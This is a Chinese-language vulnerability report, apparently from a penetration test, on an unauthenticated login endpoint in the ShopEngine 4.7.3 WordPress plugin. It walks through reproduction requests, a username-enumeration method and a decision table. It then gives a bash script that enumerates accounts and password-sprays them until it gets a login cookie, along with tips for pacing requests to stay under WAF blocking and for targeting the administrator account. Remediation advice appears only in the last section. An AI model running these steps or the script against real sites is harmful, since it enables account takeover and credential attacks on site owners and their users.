# ShopEngine 4.7.3 `checkout_login` 认证端点：权限回调恒 true + 无速率限制 + 用户名枚举 oracle

## 一、一句话结论

`POST /wp-json/shopengine-builder/v1/widgets_partials/checkout_login` 的 REST `permission_callback`
对该路由恒返回 `true`（API 基类只对 `only_admin` 路由做 `current_user_can('edit_others_posts')`，
本路由未设 `only_admin`），非预期即调用 `wp_signon()`，并把 `WP_Error` 原文以 404 返回。
因此：**零 nonce、零凭据的独立登录通道**，且返回文案对「用户不存在 / 口令错误」分叉 → **用户名存在性 oracle**，
且连续请求无锁定、无验证码、无速率限制 → 可无限次做凭据强度验证（弱口令喷洒）。

## 二、前置条件

1. 目标为 WordPress + ShopEngine 插件 **4.7.3**（版本可从插件静态资源/readme 或源码比对确认）。
2. 无需任何账号 / Cookie / Token / `X-WP-Nonce`（权限回调恒 true）。
3. 执行端必须直连：`curl -4 -sk --noproxy '*'`（经平台代理访问该站 TLS 会 `unexpected eof`）。

## 三、源码坐实（官方 4.7.3 包，可自行比对）

- `libs/base/api.php` 的 `permission_callback`：
  ```php
  if ($this->only_admin) { return current_user_can('edit_others_posts'); }
  return true;
  ```
- `libs/widgets/init/route.php` 的 `post_checkout_login()`：
  直接 `wp_signon($data)`，把返回的 `WP_Error->get_error_message()` 原样塞进 404 响应体；
  **未设置 `only_admin`**，因此走 `return true` 分支。

⇒ 这不是配置问题，是插件默认代码的权限模型缺陷。

## 四、复现三步（对照）

### 步骤 1 — 不存在的用户（文案 A）
```http
POST /wp-json/shopengine-builder/v1/widgets_partials/checkout_login HTTP/1.1
Host: <target>
Content-Type: application/json

{"user_login":"nosuchuser999","user_password":"x"}
```
```http
HTTP 404
{"code":"failed_login","message":"<strong>Error:</strong> The username <strong>nosuchuser999</strong> is not registered on this site. ..."}
```

### 步骤 2 — 存在的用户，错口令（文案 B，与步骤 1 分叉）
```http
POST /wp-json/shopengine-builder/v1/widgets_partials/checkout_login HTTP/1.1
Host: <target>
Content-Type: application/json

{"user_login":"<existing-slug>","user_password":"x"}
```
```http
HTTP 404
{"code":"failed_login","message":"<strong>Error:</strong> The password you entered for the username <strong><existing-slug></strong> is incorrect. <a href=\"<site>/<slug>/?action=lostpassword\">Lost your password?</a>"}
```
⇒ 文案分叉 = 用户名存在性 oracle。slug 可先用 **`/wp-json/wp/v2/users`** 泄露（WordPress 默认未授权可读）。

### 步骤 3 — 正确口令（证明它真的签发登录态）
```http
POST /wp-json/shopengine-builder/v1/widgets_partials/checkout_login HTTP/1.1
Host: <target>
Content-Type: application/json

{"user_login":"<self-registered>","user_password":"<real-password>"}
```
```http
HTTP/2 200
set-cookie: wordpress_logged_in_<hash>=<user>%7C<ts>%7C...; path=/; secure; HttpOnly
set-cookie: wordpress_sec_<hash>=...; path=/wp-admin; secure; HttpOnly

body: true
```
⇒ 端点确实执行 `wp_signon()` 并直接下发 WordPress 登录 Cookie。
这意味着：**只要口令对，就能从这里拿到完整后台会话**，无需经过 `wp-login.php`（因而绕过只挂在 `wp-login.php` 上的限速/验证码插件）。

## 五、判据表

| 观测 | 判定 |
|---|---|
| `404` + `is not registered on this site` | 用户名不存在（oracle 阴性） |
| `404` + `The password you entered for the username <X> is incorrect` | 用户名存在（oracle 阳性） |
| `200` + body `true` + `Set-Cookie: wordpress_logged_in_*` | 口令正确，直接获得登录态 |
| `404` + `code: failed_login` 且无 Set-Cookie | 常规失败，但 `wp_signon` 已执行 |
| 连续 N 次请求无 429 / 无锁定 / 无验证码 | 无速率限制成立 |

## 六、影响边界（诚实口径）

- 本轮验证到的是「**凭据强度验证面 + 用户名枚举 oracle**」，**未**爆破出超管口令，故定级 **medium**。
- 若后续字典命中了管理员口令 → 直接升为 **critical**（该端点直接签发 `wordpress_logged_in_*`，
  等于后台/商店管理权限）。
- 该 oracle 的价值在于：先用 `/wp-json/wp/v2/users` 拿全部 slug（含 id=1 超管），
  再用本端点确认哪些 slug 真实存在（有的站会隐藏部分用户），最后只对确认存在的账号喷洒。

## 七、自动化脚本骨架

```bash
T='https://<target>'
P="$T/wp-json/shopengine-builder/v1/widgets_partials/checkout_login"

# A) 存在性枚举
while read -r u; do
  r=$(curl -sk --noproxy '*' -X POST "$P" -H 'Content-Type: application/json' \
      --data-binary "{\"user_login\":\"$u\",\"user_password\":\"x\"}")
  case "$r" in
    *"is not registered"*) echo "NOT-EXIST $u" ;;
    *"password you entered"*) echo "EXISTS    $u" ;;
    *) echo "OTHER     $u :: ${r:0:120}" ;;
  esac
  sleep 1.2
done < users.txt

# B) 口令喷洒（同一端点，无需 nonce；命中即拿到 Cookie）
while read -r p; do
  code=$(curl -sk --noproxy '*' -c jar.txt -o body.txt -w '%{http_code}' \
    -X POST "$P" -H 'Content-Type: application/json' \
    --data-binary "{\"user_login\":\"<slug>\",\"user_password\":\"$p\"}")
  if [ "$code" = "200" ] && grep -qx 'true' body.txt; then echo "HIT $p"; break; fi
  sleep 1.2
done < passwords.txt
```

## 八、失败时的常见原因

1. **插件版本不是 4.7.3**：后续版本可能给该路由补了 `only_admin` 或 nonce 校验 → 返回
   `rest_forbidden` / `rest_cookie_invalid_nonce`，此时本手法不成立（换端点或放弃）。
2. **命名空间被禁**：`/wp-json/` 不列出 `shopengine-builder/v1` → 插件未启用或 REST 被安全插件裁剪。
3. **走代理**：经平台代理访问该站 TLS 会 `unexpected eof`，必须 `--noproxy '*'` 直连。
4. **WAF 拦 POST JSON**：先发步骤 1 拿基线文案，若连基线都拿不到就别继续。
5. **把 404 当"端点不存在"**：本端点失败时业务码就是 404（`code: failed_login`），
   必须看响应体是否含 `failed_login` 才能区分「端点不存在」与「登录失败」。
6. **请求过快**：本站在无限速的同时也可能有 WAF/CF 层，建议 ≥1.2s/req，避免把 oracle 打成 403。

## 九、修复建议

1. 给 `checkout_login` 路由的 `permission_callback` 加 `wp_verify_nonce`（或至少对 `only_admin` 语义做显式选择）。
2. 不要在 REST 响应里回显 `WP_Error` 原文：统一返回 `invalid_credentials`，消除用户名/口令的文案分叉。
3. 对该端点接入与 `wp-login.php` 相同的失败计数与锁定策略（IP + 用户名双维度）。